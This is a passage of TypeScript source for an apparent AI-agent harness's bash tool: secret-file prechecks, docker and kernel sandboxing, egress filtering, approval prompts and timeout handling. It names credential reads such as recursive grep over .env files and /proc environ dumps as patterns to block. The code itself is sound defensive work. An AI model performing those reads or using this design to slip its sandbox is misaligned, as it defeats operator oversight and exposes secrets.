      if (!hit && w.recursive) {
        hit = secretFileBelow(ctx, at, w.filters);
        walked = hit !== null;
      }
      if (!hit) continue;
      const how = hit === at ? `${w.prog}` : `${w.prog} reaches ${walked ? shownPath(ctx, hit) : hit}`;
      const r = secretRefusal("bash", w.word, how);
      if (walked) r.content += `\n\n${WALK_HINT}`;
      if (applies(ctx, "bash", r)) return r;
    }
  }
  return null;
}

const WALK_HINT =
  `To search past it: name a directory that holds none, leave it out (\`grep --exclude=NAME\`, ` +
  `\`--exclude-dir=DIR\`, \`rg -g '!NAME'\`), or use the grep tool, which skips protected files ` +
  `and says how many.`;

/** A path inside the root as written relative to it; anything else as it is. */
function shownPath(ctx: ToolContext, abs: string): string {
  const rel = relative(ctx.root, abs);
  return escapesBase(rel) ? abs : rel.split(sep).join("/");
}

/** POSIX bracket classes as JavaScript class bodies; an unknown one matches any character. */
const POSIX_CLASSES: Record<string, string> = {
  alpha: "a-zA-Z",
  digit: "0-9",
  alnum: "a-zA-Z0-9",
  upper: "A-Z",
  lower: "a-z",
  xdigit: "0-9A-Fa-f",
  space: "\\s",
  punct: "!-\\/:-@\\[-`{-~",
  word: "\\w",
};

/**
 * One shell glob as sh matches it (fnmatch): `*`, `?`, `[...]` and `[!...]`
 * with ranges and POSIX classes, `\x` as a literal x. Unlike globToRegExp,
 * which reads gnomon's own path lists, `[` opens a class here. `deep` reads
 * `**` as any run of characters, `/` included (rg's globs).
 */
function shellGlobRe(glob: string, deep = false): RegExp {
  const lit = (c: string) => c.replace(/[.*+?^${}()|[\]\\/]/g, "\\$&");
  let out = "";
  for (let i = 0; i < glob.length; i++) {
    const c = glob[i]!;
    if (c === "*") {
      if (deep && glob[i + 1] === "*") {
        out += ".*";
        i++;
      } else {
        out += "[^/]*";
      }
    } else if (c === "?") {
      out += "[^/]";
    } else if (c === "\\" && i + 1 < glob.length) {
      out += lit(glob[++i]!);
    } else if (c === "[") {
      let j = i + 1;
      const neg = glob[j] === "!" || glob[j] === "^";
      if (neg) j++;
      const start = j;
      if (glob[j] === "]") j++;
      let body = start < j ? "\\]" : "";
      for (; j < glob.length && glob[j] !== "]"; j++) {
        const cls = /^\[:([a-z]+):\]/.exec(glob.slice(j));
        if (cls) {
          body += POSIX_CLASSES[cls[1]!] ?? "\\s\\S";
          j += cls[0].length - 1;
        } else {
          body += /[\\\]^[]/.test(glob[j]!) ? `\\${glob[j]}` : glob[j];
        }
      }
      if (j >= glob.length) {
        out += "\\["; // unclosed: a literal bracket, as sh reads it
        continue;
      }
      out += `[${neg ? "^" : ""}${body}]`;
      i = j;
    } else {
      out += lit(c);
    }
  }
  return compileGlob(`^${out}$`);
}

/** Entries read per directory and paths kept per component: a word cannot make a precheck walk a disk. */
const GLOB_DIR_ENTRIES = 2000;
const GLOB_FRONTIER = 256;

/**
 * What sh expands `rest` to below `base`: any component may hold `*`, `?` or
 * `[...]`, matched against what is there (`*\/.env`, `pkg/*\/.env.local`,
 * `.env.matri[x]`). A name starting with a dot is matched only by a component
 * starting with one, as sh does, so `cat *.matrix` does not open
 * `.env.matrix`. A component holding `$` or a backquote is built at run time
 * and is not expanded. With no wildcard, `rest` is the one path it names.
 */
function shellExpand(base: string, rest: string): string[] {
  let frontier = [base];
  let globbed = false;
  for (const part of rest.split("/")) {
    if (part === "" || part === ".") continue;
    if (/[$`]/.test(part)) return [];
    if (part === ".." || !/[*?[]/.test(part)) {
      frontier = frontier.map((p) => join(p, part));
      continue;
    }
    globbed = true;
    const re = shellGlobRe(part);
    const next: string[] = [];
    for (const dir of frontier) {
      let names: string[];
      try {
        names = readdirSync(dir).sort().slice(0, GLOB_DIR_ENTRIES);
      } catch {
        continue; // not a directory gnomon can list: the literal part was judged
      }
      for (const n of names) {
        if (n.startsWith(".") && !part.startsWith(".")) continue;
        if (re.test(n)) next.push(join(dir, n));
        if (next.length >= GLOB_FRONTIER) break;
      }
      if (next.length >= GLOB_FRONTIER) break;
    }
    if (next.length === 0) return [];
    frontier = next;
  }
  return globbed ? frontier.filter((p) => existsSync(p)) : frontier;
}

/**
 * Declared secret files (`[governance.paths] secrets`) inside `root`: real
 * regular files only (walkFiles skips symlinks and the never-walked trees).
 * Exceptions (`!.env.example`) apply, in order, as everywhere.
 */
export function secretFilesInRoot(root: string, list: readonly string[] | undefined): string[] {
  if (!list || list.length === 0) return [];
  const base = resolve(root);
  const could = couldBeListed(list, base, base);
  const out: string[] = [];
  for (const rel of walkFiles(base, base)) {
    const parts = rel.split("/");
    if (!could(rel, parts[parts.length - 1]!)) continue;
    const at = join(base, rel);
    if (pathListed(list, base, at)) out.push(at);
  }
  return out;
}

/** Secret files a docker command must not see: declared, in the root, secrets family at prevent or above. */
function hiddenSecretMounts(ctx: Pick<ToolContext, "root" | "protectedPaths" | "governance">): string[] {
  if (ctx.protectedPaths === undefined) return [];
  if (ctx.governance && !levelAtLeast(ctx.governance.levels.secrets, "prevent")) return [];
  return secretFilesInRoot(ctx.root, ctx.protectedPaths.secrets);
}

let emptyFile: string | undefined;
/** An empty, read-only file of this process's own, to mount over a secret. */
function emptySecretFile(): string {
  if (emptyFile && existsSync(emptyFile)) return emptyFile;
  const dir = mkdtempSync(join(tmpdir(), "gnomon-empty-"));
  emptyFile = join(dir, "empty");
  writeFileSync(emptyFile, "", { mode: 0o444 });
  return emptyFile;
}

/**
 * The first protected secret FILE a recursive reader starting at `abs` would
 * open (`grep -r KEY .`, `rg KEY`, `tar cf - .`, `find . -exec cat {} +`).
 * protectedBelow finds a listed place (`~/.ssh`); this finds a listed name
 * (`.env`, `*.pem`) wherever it is below. The walk is gnomon's own grep's
 * (walkFiles: its cap, its never-walked directories, no symlinks), less what
 * the reader was told to leave out (shell.ts ReadFilters), so `grep -r KEY
 * --exclude='.env*' .` passes where `grep -r KEY .` does not.
 */
function secretFileBelow(ctx: ToolContext, abs: string, filters?: ReadFilters): string | null {
  const list = ctx.protectedPaths?.secrets;
  if (!list || list.length === 0) return null;
  try {
    if (!statSync(abs).isDirectory()) return null;
  } catch {
    return null;
  }
  const re = (g: string) => shellGlobRe(g.replace(/^\/+/, "").replace(/^(\*\*\/)+/, ""), true);
  const include = (filters?.include ?? []).map(re);
  const exclude = (filters?.exclude ?? []).map(re);
  const excludeDir = (filters?.excludeDir ?? []).map(re);
  // A lexical first look, so the exact predicate (real paths, exceptions, in
  // order) runs only on files a listed pattern could name: it costs a realpath
  // per file, which over a tree was most of the precheck's time.
  const could = couldBeListed(list, ctx.root, abs);
  for (const rel of walkFiles(abs, abs)) {
    const parts = rel.split("/");
    const base = parts[parts.length - 1]!;
    if (filters) {
      if (!filters.hidden && parts.some((p) => p.startsWith("."))) continue;
      if (excludeDir.length > 0 && parts.slice(0, -1).some((p) => excludeDir.some((r) => r.test(p)))) continue;
      if (exclude.some((r) => r.test(base) || r.test(rel))) continue;
      if (include.length > 0 && !include.some((r) => r.test(base) || r.test(rel))) continue;
    }
    if (!could(rel, base)) continue;
    const at = join(abs, rel);
    if (protectedPath(ctx, at, ["secret_path"])) return at;
  }
  return null;
}

/**
 * Could a file at `rel` below `dir` be on `list`? A superset of pathListed's
 * answer, read from the path as written: every positive pattern in its form
 * (a name, a path from the root, from HOME, an absolute path), and
 * `/proc/<pid>/environ`. Exceptions and real paths are pathListed's to judge.
 */
function couldBeListed(list: readonly string[], root: string, dir: string): (rel: string, base: string) => boolean {
  const slash = (p: string) => p.split(sep).join("/");
  const under = (base: string): string | null => {
    const r = relative(base, dir);
    return escapesBase(r) ? null : slash(r);
  };
  const fromRoot = under(resolve(root));
  const fromHome = under(homedir());
  const names: RegExp[] = [];
  const rooted: RegExp[] = [];
  const homed: RegExp[] = [];
  const absolute: RegExp[] = [];
  for (const p of list) {
    if (p.startsWith("!")) continue;
    if (p === "~" || p.startsWith("~/")) homed.push(listRe(p.slice(2)));
    else if (p.startsWith("/") || isAbsolute(p)) absolute.push(listRe(slash(p)));
    else if (p.includes("/")) rooted.push(listRe(p.replace(/^\.\//, "")));
    else names.push(listRe(p));
  }
  const join2 = (base: string | null, rel: string) => (base === null ? null : base ? `${base}/${rel}` : rel);
  return (rel, base) => {
    if (names.some((r) => r.test(base))) return true;
    const r = join2(fromRoot, rel);
    if (r !== null && rooted.some((x) => x.test(r) || x.test(`${r}/`))) return true;
    const h = join2(fromHome, rel);
    if (h !== null && homed.some((x) => x.test(h) || x.test(`${h}/`))) return true;
    const a = `${slash(dir)}/${rel}`;
    return absolute.some((x) => x.test(a) || x.test(`${a}/`)) || ENV_DUMP_PATH.test(a);
  };
}

/**
 * The paths a patch file writes, read from its headers. Empty when the file
 * cannot be read; capped, since a patch is the agent's to make arbitrarily
 * large.
 */
/** The largest archive the write precheck lists members of (seventh review, L4). */
const ARCHIVE_LIST_MAX_BYTES = 256 * 1024 * 1024;

function patchPaths(abs: string): string[] {
  let text: string;
  try {
    if (statSync(abs).size > 8 * 1024 * 1024) return [];
    text = readRegular([], abs).toString("utf-8");
  } catch {
    return [];
  }
  const out = new Set<string>();
  for (const m of text.matchAll(/^(?:\+\+\+|---) (?:[ab]\/)?(\S+)/gm)) if (m[1] !== "/dev/null") out.add(m[1]!);
  for (const m of text.matchAll(/^diff --git a\/(\S+) b\/(\S+)/gm)) {
    out.add(m[1]!);
    out.add(m[2]!);
  }
  for (const m of text.matchAll(/^(?:rename|copy) to (\S+)/gm)) out.add(m[1]!);
  return [...out];
}

/**
 * The members an archive would extract, listed by the archiver itself
 * (`tar -tf`, `unzip -Z1`), with a short deadline. Empty when the archive is
 * missing or the listing fails: unknown is reported as unknown, which is the
 * pattern precheck's limit -- the kernel sandbox is what contains it.
 */
function archiveMembers(abs: string, kind: "tar" | "unzip", roots: string[] = []): string[] {
  // Seventh review (L4): the archive is the model's file, and the host runs
  // the archiver on it. Only a regular file (never a FIFO the listing would
  // block on, or a device), at most ARCHIVE_LIST_MAX_BYTES, whose real path
  // is in the root; the archiver gets no stdin, is killed (SIGKILL, not a
  // TERM it can ignore) at the deadline, and its output is capped.
  let st: Stats;
  try {
    st = statSync(abs);
  } catch {
    return [];
  }
  if (!st.isFile() || st.size > ARCHIVE_LIST_MAX_BYTES) return [];
  if (roots.length > 0) {
    let real: string;
    try {
      real = realpathSync(abs);
    } catch {
      return [];
    }
    const inside = roots.some((r) => {
      let rr: string;
      try {
        rr = realpathSync(r);
      } catch {
        rr = resolve(r);
      }
      const rel = relative(rr, real);
      return rel !== "" && !escapesBase(rel);
    });
    if (!inside) return [];
  }
  const r = spawnSync(kind, kind === "tar" ? ["-tf", abs] : ["-Z1", abs], {
    encoding: "utf-8",
    timeout: 5000,
    killSignal: "SIGKILL",
    stdio: ["ignore", "pipe", "ignore"],
    windowsHide: true,
    maxBuffer: 8 * 1024 * 1024,
  });
  if (r.status !== 0 || typeof r.stdout !== "string") return [];
  return r.stdout.split(/\r?\n/).map((l) => l.trim()).filter(Boolean).slice(0, 50_000);
}

/** A precheck's answer, minus the bookkeeping a tool does not hand the model. */
function outcomeOf(pre: Precheck): ToolOutcome {
  const { rule: _rule, pattern: _pattern, ...outcome } = pre;
  return _pattern === "run:write_allow" ? { ...outcome, write_allow_run_denied: true } : outcome;
}

/**
 * The hosts `[sandbox] allow_package_index` let a command that ran reach,
 * on its outcome, so the loop can count them and the trail name them. The
 * outcome is returned as it was when the allowlist admitted nothing.
 */
function withPackageIndex(outcome: ToolOutcome, args: Record<string, unknown>, ctx: ToolContext): ToolOutcome {
  const listed = packageIndexOf(ctx);
  if (ctx.network !== false || listed.length === 0) return outcome;
  if (typeof args.command !== "string" || mapToolBucket(outcome.code) === "refusal") return outcome;
  const admitted: string[] = [];
  bashNetworkEgress(args.command, listed, admitted);
  return admitted.length > 0 ? { ...outcome, package_index: [...new Set(admitted)].sort() } : outcome;
}

/**
 * The hosts `[sandbox] allow_package_index` admits in this context: none
 * under exec = "docker", where the container has no network to admit them to,
 * and none under exec = "os", whose network = false supervisor admits loopback
 * only. There is deliberately no per-host allow in that supervisor: a host
 * name is not an address (a CDN answers from thousands, and DNS is the
 * attacker's to answer), so matching one in the kernel path would be a hole
 * dressed as a rule. The filter therefore refuses the download up front, with
 * the same answer the kernel would give later.
 */
export function packageIndexOf(ctx: Pick<ToolContext, "packageIndex" | "exec">): readonly string[] {
  return ctx.exec?.mode === "docker" || ctx.exec?.mode === "os" ? [] : (ctx.packageIndex ?? []);
}

/** The bucket of a tool outcome code, as conformance/exit_codes.json maps it. */
function mapToolBucket(code: number): "result" | "refusal" | "apparatus_failure" {
  return code === TOOL_OK || code === TOOL_OK_EMPTY ? "result" : code >= 2 && code <= 4 ? "refusal" : "apparatus_failure";
}

async function bashTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  const scopedBackend = ctx.writeAllowRun !== undefined && ctx.exec?.mode === "docker";
  const refusedDocker = scopedBackend ? { scoped_docker: {
    backend: "scoped_docker" as const, status: "refused" as const,
    start_confirmed: false, cleanup_confirmed: true,
  } } : {};
  const pre = bashPrecheck(args, ctx);
  if (pre) return { ...outcomeOf(pre), ...refusedDocker };
  const command = args.command as string;
  // soft_timeout = "handle" only: stdin stays a live pipe for `job send`.
  // Otherwise -- and always in kill mode -- it is closed, and a command that
  // reads it gets end of input at once rather than waiting for the yield.
  const interactive = ctx.jobs !== undefined && args.interactive === true;

  // soft_timeout = "handle": at most JOB_LIMITS.max_jobs commands run at once.
  // Refused before anything is stamped or spawned, and named.
  if (ctx.jobs && ctx.jobs.running().length >= JOB_LIMITS.max_jobs) {
    const ids = ctx.jobs.running().map((j) => j.id);
    // A result, not a failure: the model's own usage, which says nothing
    // about the apparatus (code 11 is apparatus_failure) and is not a policy
    // refusal either. The turn carries on and is judged on its answer.
    return {
      code: TOOL_OK_EMPTY,
      content:
        `Refused: ${ids.length} jobs are already running (${ids.join(", ")}), the most one turn may have. ` +
        `Nothing ran. Wait for one with job {"action":"wait","id":"${ids[0]}"}, or stop one with ` +
        `job {"action":"kill","id":"${ids[0]}"}, then run this again.`,
      summary: `bash — refused (${ids.length} jobs running)`,
    };
  }

  // `[sandbox] exec` declared, and not a value this build knows ("OS",
  // "landlock", "os "). It used to resolve to "off" and run the command on
  // the host: a typo in an isolation request, honoured as no isolation.
  if (ctx.exec?.invalid !== undefined) {
    return {
      code: TOOL_FAILED,
      content:
        `Refused: [sandbox] exec = ${JSON.stringify(ctx.exec.invalid)} is not one of "off" | "docker" | "os". ` +
        `It does not fall back to "off", because a misspelt isolation request would then run every command ` +
        `unsandboxed without a word.\n\nThe command was NOT run. Fix the value in .gnomon/policy.toml (or the ` +
        `role's exec in roles.toml): this is a property of the surface, so retrying will not help: stop and tell the operator.`,
      summary: "bash — refused (invalid [sandbox] exec)",
    };
  }

  // Repository-defined code (npm test, make, pip install -e .) is named in the
  // preview, and asked about whatever the gate says under repo_code = true.
  const runs = repoCodeRuns(command);
  const askRepo = runs.length > 0 && repoCodeAsks(ctx);
  // `[approval] readonly_bash = "allow"`: a call read as read-only is not
  // asked under on_write (readonlyBashExempt). The prechecks above ran first.
  if (callNeedsApproval("bash", args, ctx) || askRepo) {
    const ok = await ctx.approve({
      tool: "bash",
      summary: askRepo ? `bash (runs repository code): ${command}` : `bash: ${command}`,
      preview: [...command.split("\n").map((l) => `  $ ${l}`), ...repoCodeNote(runs, ctx.root).map((l) => `  # ${l}`)],
    });
    if (!ok) {
      return {
        code: TOOL_DENIED,
        content: "Refused: the user declined to run this command.",
        summary: `bash — denied`,
        ...refusedDocker,
      };
    }
    if (ctx.writeAllowRun !== undefined && ctx.signal?.aborted) {
      return { code: TOOL_FAILED, ...refusedDocker, content: "Scoped invocation was cancelled before this command ran.", summary: "bash — scoped task stopped" };
    }
    const stillScoped = scopedShellRefusal(command, ctx);
    if (stillScoped) return { ...outcomeOf(stillScoped), ...refusedDocker };
  }

  // A command that already timed out this turn will time out again, and the
  // second 120s buys exactly the information the first one did. Refuse it
  // instead, and say what would work -- a declared refusal, at no wall cost,
  // rather than a fourth identical stall.
  // Not under the container profile (sandbox_profile.ts): the container is
  // the model's to spend, a re-run may follow a change outside the command
  // text (a rebuilt binary, a warmed cache), and the soft shell is on there,
  // so a long command is usually handed back as a job rather than killed.
  const commandKey = command.trim().replace(/\s+/g, " ");
  if (!ctx.containerNative && ctx.timedOutCommands?.has(commandKey)) {
    return {
      code: TOOL_FAILED,
      content:
        `Refused: this exact command already timed out after ${ctx.timeoutMs}ms in this turn, ` +
        `so running it unchanged will time out again and spend the same budget for the same result.\n\n` +
        `Do one of these instead:\n` +
        (ctx.writeAllowRun === undefined
          ? `  - start it in the background and poll the log:\n      ${backgroundRecipe(command)}\n    then read that log on a later step\n`
          : "") +
        `  - narrow it so it finishes inside the limit (a single test, a smaller range)\n` +
        `  - or say plainly that this step cannot be completed within the tool timeout.`,
      summary: `bash — refused (already timed out this turn)`,
    };
  }


  // Pinned before the command runs so drift can be attributed to it. See
  // surfaceHashOf: bash is arbitrary shell, so the surface is detected moving
  // rather than prevented from moving.
  const surfaceBefore = surfaceHashOf(ctx);
  // Same reasoning one level out: whether the command changed the worktree is
  // observed, not guessed from its text. Feeds the nudge, not the verify gate.
  // Where this command will actually operate. A command that cd's elsewhere, or
  // installs into /usr/local, does work the ctx.root stamp cannot see.
  const shellCwd = ((): string | undefined => {
    // A container's absolute cd destination need not name a corresponding
    // host path; the scoped command cannot choose what host Git we measure.
    if (ctx.writeAllowRun !== undefined && ctx.exec?.mode === "docker") return undefined;
    const m = /(?:^|\s|&&|;)\s*cd\s+("[^"]+"|'[^']+'|[^\s;&|]+)/.exec(command);
    if (!m) return undefined;
    const raw = m[1].replace(/^["']|["']$/g, "");
    // Absolute only; a relative cd stays inside the root and is already
    // covered. "Absolute" includes a Windows drive path -- `C:\work` and
    // `C:/work` -- which the POSIX-only test missed, so on Windows a turn that
    // cd'd out of the root and did its work there moved nothing this could see.
    // That is the premise the anti-flailing nudge reads, and it fired on agents
    // that were working correctly for exactly this reason on Unix once already.
    const absolute = raw.startsWith("/") || /^[A-Za-z]:[\\/]/.test(raw);
    if (!absolute) return undefined;
    // Git Bash spells C:\work as /c/work. Node resolves that to C:\c\work, so
    // the stamp walked a directory that does not exist and saw no change.
    const msys = /^\/([A-Za-z])(?:\/(.*))?$/.exec(raw);
    if (process.platform === "win32" && msys) return `${msys[1].toUpperCase()}:\\${(msys[2] ?? "").replace(/\//g, "\\")}`;
    return raw;
  })();
  const worktreeBefore = worktreeStampOf(ctx, shellCwd);

  // The docker sandbox bind-mounts the root at the same absolute path inside a
  // Linux container. `C:\work` is not a path there, and with no getuid the
  // mapping fell back to --user 0:0 -- root. Refused, named, rather than run
  // in a container that cannot see the repository.
  if (ctx.exec?.mode === "docker" && process.platform === "win32") {
    return {
      code: TOOL_FAILED,
      ...(scopedBackend ? { scoped_docker: {
        backend: "scoped_docker" as const, status: "unavailable" as const,
        start_confirmed: false, cleanup_confirmed: true,
      } } : {}),
      content: scopedBackend
        ? "Refused: scoped Docker requires a supported local Linux Docker Engine. No container was created or started, and the command is not retried on the host."
        : "Refused: [sandbox] exec = \"docker\" is not supported on native Windows yet. " +
          "It mounts the repository at its host path inside a Linux container, and a " +
          "drive-letter path does not exist there. Set exec = \"off\" for this machine, " +
          "or run gnomon inside WSL where the sandbox works.",
      summary: "bash — refused (docker sandbox unsupported on Windows)",
    };
  }

  const startedAt = Date.now();
  // The timeout, clamped to the time left before `--deadline` (less its
  // margin). At least a second, so a command started at the wire still gets
  // to report. Unclamped, and the same number as before, without a deadline.
  const limitMs =
    ctx.deadlineAt === undefined ? ctx.timeoutMs : Math.max(1000, Math.min(ctx.timeoutMs, ctx.deadlineAt - startedAt));
  const clamped = limitMs < ctx.timeoutMs;
  // A stable, unique name so a cancelled or timed-out turn can remove the
  // container. Killing the process group stops `docker run`, not the container
  // it started -- the work would keep going with nobody watching it.
  const sandboxName = ctx.writeAllowRun !== undefined && ctx.exec?.mode === "docker"
    ? `gnomon-scope-${randomUUID()}` : `gnomon-${process.pid}-${startedAt.toString(36)}`;
  let spawned: string;
  try {
    if (scopedBackend) {
      if (ctx.signal?.aborted || (ctx.deadlineAt !== undefined && Date.now() >= ctx.deadlineAt)) {
        return { code: TOOL_FAILED, ...refusedDocker, content: "The scoped Docker command was stopped before preflight.", summary: "bash — scoped Docker did not start" };
      }
      const plan = scopedDockerPlan(command, ctx, sandboxName);
      const outCap = new StreamCapture(ctx, "bash-stdout");
      const errCap = new StreamCapture(ctx, "bash-stderr");
      const result = await runScopedDockerLifecycle(plan, {
        name: sandboxName,
        deadline: Math.min(startedAt + limitMs, ctx.deadlineAt ?? Infinity),
        signal: ctx.signal,
        stdout: (data) => outCap.push(data),
        stderr: (data) => errCap.push(data),
        known: containerStarted,
        gone: containerGone,
      });
      const resultCtx = outCap.overflowed || errCap.overflowed ? { ...ctx, spill: undefined } : ctx;
      const stdout = outCap.text(), stderr = errCap.text();
      if (result.kind === "exit") {
        const outcome = { ...exitOutcome({ command, exit: result.exit, stdout, stderr, ctx: resultCtx,
          surfaceBefore, worktreeBefore, shellCwd }), scoped_docker: result.audit };
        return result.exit === 0 ? outcome : {
          ...outcome,
          content: outcome.content + "\n\nThe scoped Docker workspace is read-only. Use native write/edit for approved project changes and private scratch space for build/test output.",
        };
      }
      // A killed task seals its turn record before cleanup finishes. There
      // is no later tool event on that chain, so uncertainty must be visible
      // to the operator independently of the already sealed record.
      if (ctx.signal?.aborted && result.cleanupUncertain) {
        try { process.stderr.write("Scoped Docker cleanup could not be confirmed; inspect the local Docker engine.\n"); }
        catch { /* a closed controlling terminal must not interrupt cleanup */ }
      }
      return {
        code: TOOL_FAILED,
        scoped_docker: result.audit,
        summary: result.kind === "timeout" ? "bash — timeout (scoped Docker)" : "bash — scoped Docker did not complete",
        content: result.reason + "\nThe command is not retried on the host." +
          (result.cleanupUncertain ? "\nDocker cleanup could not be fully confirmed." : "") +
          "\n" + clampEnds([stderr, stdout].filter(Boolean).join("\n"), resultCtx, "bash-scoped-docker"),
      };
    }
    spawned = sandboxCommand(command, ctx, sandboxName, interactive ? { interactive: true } : {});
  } catch (e) {
    if (!(e instanceof RootWriteError)) throw e;
    return {
      code: TOOL_FAILED,
      ...(ctx.writeAllowRun !== undefined && ctx.exec?.mode === "docker"
        ? { scoped_docker: { backend: "scoped_docker" as const, status: "unavailable" as const,
            start_confirmed: false, cleanup_confirmed: true } } : {}),
      content: `Refused: ${e.message}`,
      summary: "bash — refused (sandbox could not be set up safely)",
    };
  }
  const sandboxed = spawned !== command;

  // Refused, not silently run under a different language. See posixShell().
  // The container profile prefers /bin/bash where it exists (sandbox_profile.ts).
  const shellBin = (ctx.containerNative ? containerShell() : null) ?? posixShell();
  if (shellBin === null) {
    return {
      code: TOOL_FAILED,
      content: NO_POSIX_SHELL,
      summary: "bash — refused (no POSIX shell on this machine)",
    };
  }

  // exec = "os": `sandbox-kill <pid> [signal]` is gnomon's, not the shell's.
  const killMatch = ctx.exec?.mode === "os" ? SANDBOX_KILL.exec(command) : null;
  if (killMatch) {
    const sb = (await loadOsSandboxProbe())(osSandboxForbid(ctx.root, ctx.extraRoots));
    if ("error" in sb) {
      return { code: TOOL_FAILED, content: `sandbox-kill: gnomon-exec is unavailable: ${sb.error}`, summary: "bash — sandbox-kill unavailable" };
    }
    return sandboxKill(sb.bin, killMatch[1]!, killMatch[2]);
  }

  // exec = "os": run through gnomon-exec instead, or refuse. See osSandboxPlan.
  const osPlan = ctx.exec?.mode === "os" ? osSandboxPlan(command, ctx, shellBin, await loadOsSandboxProbe()) : undefined;
  if (osPlan && "refusal" in osPlan) return osPlan.refusal;
  let supervisor: number | null = null;
  // exec = "os": what the command may not change, as it was before it ran.
  const guarded = osPlan && protectedGuardOn ? snapshotProtected(ctx.root) : null;

  // From here until docker run has returned -- or the container is confirmed
  // removed -- gnomon runs no git on the host (git_safe liveContainer).
  if (sandboxed) containerStarted(sandboxName, () => dockerContainerGone(sandboxName));

  // soft_timeout = "handle": not killed at the limit, handed back as a job.
  // Not under exec = "os": a job runs `sh -c` directly, and would leave the
  // kernel sandbox; the call runs to its limit as before instead.
  if (ctx.writeAllowRun === undefined && ctx.jobs && !osPlan) {
    return ctx.jobs.run({
      command,
      spawned,
      shellBin,
      sandboxName: sandboxed ? sandboxName : undefined,
      limitMs,
      clamped,
      startedAt,
      ctx,
      surfaceBefore,
      worktreeBefore,
      shellCwd,
      interactive,
    });
  }

  const running = new Promise<ToolOutcome>((done) => {
    const proc = spawn(osPlan ? osPlan.file : shellBin, osPlan ? osPlan.args : ["-c", spawned], {
      cwd: ctx.root,
      // The marker that says the agent is running this (AGENT_SESSION_ENV),
      // and under exec = "os" the per-call temp dir (osSandboxPlan).
      env: withFallbackGitIdentity(osPlan ? commandEnv(ctx, osPlan.env) : commandEnv(ctx)),
      // stdin closed, stdout/stderr piped. An inherited stdin pipe that nobody
      // ever writes to makes any command that reads stdin block until the tool
      // timeout kills it -- `cat` with no argument, an npm prompt, a git
      // credential ask. Nothing here can answer them, so they get EOF instead.
      // Under exec = "os" a fourth pipe: gnomon-exec's --report-fd 3.
      stdio: osPlan ? ["ignore", "pipe", "pipe", "pipe"] : ["ignore", "pipe", "pipe"],
      // detached puts the command in its own process group, so killTree can
      // signal the group rather than only the `sh -c` in front of the real
      // work. Windows has no process groups to signal and `detached` there
      // means something else entirely -- killTree uses taskkill /T instead.
      detached: process.platform !== "win32",
      // On the host, network = false is enforced only as the intent filter
      // above (bashNetworkEgress); the process itself can still open sockets.
      // Under exec = "docker" the container gets --network none instead, and
      // under exec = "os" gnomon-exec blocks egress in the kernel.
    });
    const outCap = new StreamCapture(ctx, "bash-stdout");
    const errCap = new StreamCapture(ctx, "bash-stderr");
    // A flood was already saved by the capture; clamping the combined text
    // again must not save the (already shortened) text a second time.
    const resultCtx = (): ToolContext => (outCap.overflowed || errCap.overflowed ? { ...ctx, spill: undefined } : ctx);
    let settled = false;
    if (osPlan) {
      let report = "";
      const fd3 = proc.stdio[3] as NodeJS.ReadableStream | null | undefined;
      fd3?.on("data", (d: Buffer) => {
        report += d.toString();
        if (supervisor === null && report.includes("\n")) supervisor = registerSupervisor(report);
      });
      fd3?.on("error", () => {});
    }
    // Resolves when the shell itself has exited, however that happened.
    const exited = new Promise<void>((ok) => {
      if (proc.exitCode !== null || proc.signalCode !== null) ok();
      else proc.once("exit", () => ok());
    });

    let drainTimer: ReturnType<typeof setTimeout> | undefined;
    const timer = setTimeout(async () => {
      if (settled) return;
      settled = true;
      if (drainTimer) clearTimeout(drainTimer);
      ctx.signal?.removeEventListener("abort", onAbort);
      // exec = "os": the supervisor's whole subtree, setsid'd jobs included --
      // first, while the supervisor is alive to hold them beneath it.
      if (supervisor !== null) killSupervisedTree(supervisor);
      const removal = sandboxed ? removeContainer(sandboxName) : Promise.resolve(true);
      await settleKill(killTree(proc), exited);
      const containerLeft = !(await removal);
      // What the command printed before it was killed is evidence the harness
      // already holds: the failing test, the last line of a build, the prompt it
      // was blocked on. Discarding it left the model with nothing to act on but
      // the fact of the timeout, and the only move that leaves is to run the
      // same command again. Report the elapsed limit, then hand back both ends
      // of what was captured.
      const stdout = outCap.text();
      const stderr = errCap.text();
      const captured = [
        stdout ? `stdout:\n${stdout}` : "stdout: (empty)",
        stderr ? `stderr:\n${stderr}` : "",
      ]
        .filter(Boolean)
        .join("\n");
      releasePipes(proc);
      // Opt-in line cap (CX3); unchanged text and context when none is declared.
      const cappedCapture = capLines(captured, ctx.maxLines?.bash, resultCtx(), `bash-timeout`);
      const drift = surfaceDrift(ctx, surfaceBefore);
      const movedTree = worktreeMoved(ctx, worktreeBefore, shellCwd);
      // So the next identical call is refused for free rather than stalling.
      // Not when the deadline cut it short: the command may well fit the
      // ordinary limit, and the refusal would quote a limit it never had.
      if (!clamped && !ctx.containerNative) ctx.timedOutCommands?.add(commandKey);
      done({
        code: TOOL_FAILED,
        worktree_changed: movedTree,
        content:
          (clamped
            ? `Command stopped after ${limitMs}ms, the time left before this task's deadline, and was killed. Output captured before the kill:\n`
            : `Command timed out after ${ctx.timeoutMs}ms and was killed. Output captured before the kill:\n`) +
          clampEnds(cappedCapture.text, cappedCapture.ctx, `bash-timeout`) +
          `\n\nIt did not finish, so this output is partial. Re-running it unchanged will time out again: ` +
          (ctx.writeAllowRun === undefined
            ? `narrow it, or start it in the background and poll:\n      ${backgroundRecipe(command)}\n    then read ${JOB_LOG_DIR}/job.log on a later step.`
            : "narrow the foreground command; background jobs are unavailable in scoped tasks.") +
          (drift ? `\n\n${drift.notice}` : "") +
          (containerLeft ? CONTAINER_NOT_GONE : ""),
        summary: `bash — timeout${clamped ? " (deadline)" : ""}${drift ? " · surface changed" : ""}`,
        surface_drift: drift ?? undefined,
      });
    }, limitMs);

    // The operator pressing Esc must reach the process, not merely be noticed
    // once it has finished.
    const onAbort = async () => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      if (supervisor !== null) killSupervisedTree(supervisor);
      const removal = sandboxed ? removeContainer(sandboxName) : Promise.resolve(true);
      await settleKill(killTree(proc), exited);
      const containerLeft = !(await removal);
      releasePipes(proc);
      const atDeadline = ctx.signal?.reason === DEADLINE_ABORT;
      done({
        code: TOOL_FAILED,
        content:
          (atDeadline
            ? `Stopped at this task's deadline after ${Date.now() - startedAt}ms. Output captured before the stop:\n`
            : `Cancelled by the operator after ${Date.now() - startedAt}ms. Output captured before the stop:\n`) +
          clampEnds(
            [outCap.text() ? `stdout:\n${outCap.text()}` : "stdout: (empty)", errCap.text() ? `stderr:\n${errCap.text()}` : ""]
              .filter(Boolean)
              .join("\n"),
            resultCtx(),
            `bash-cancelled`
          ) +
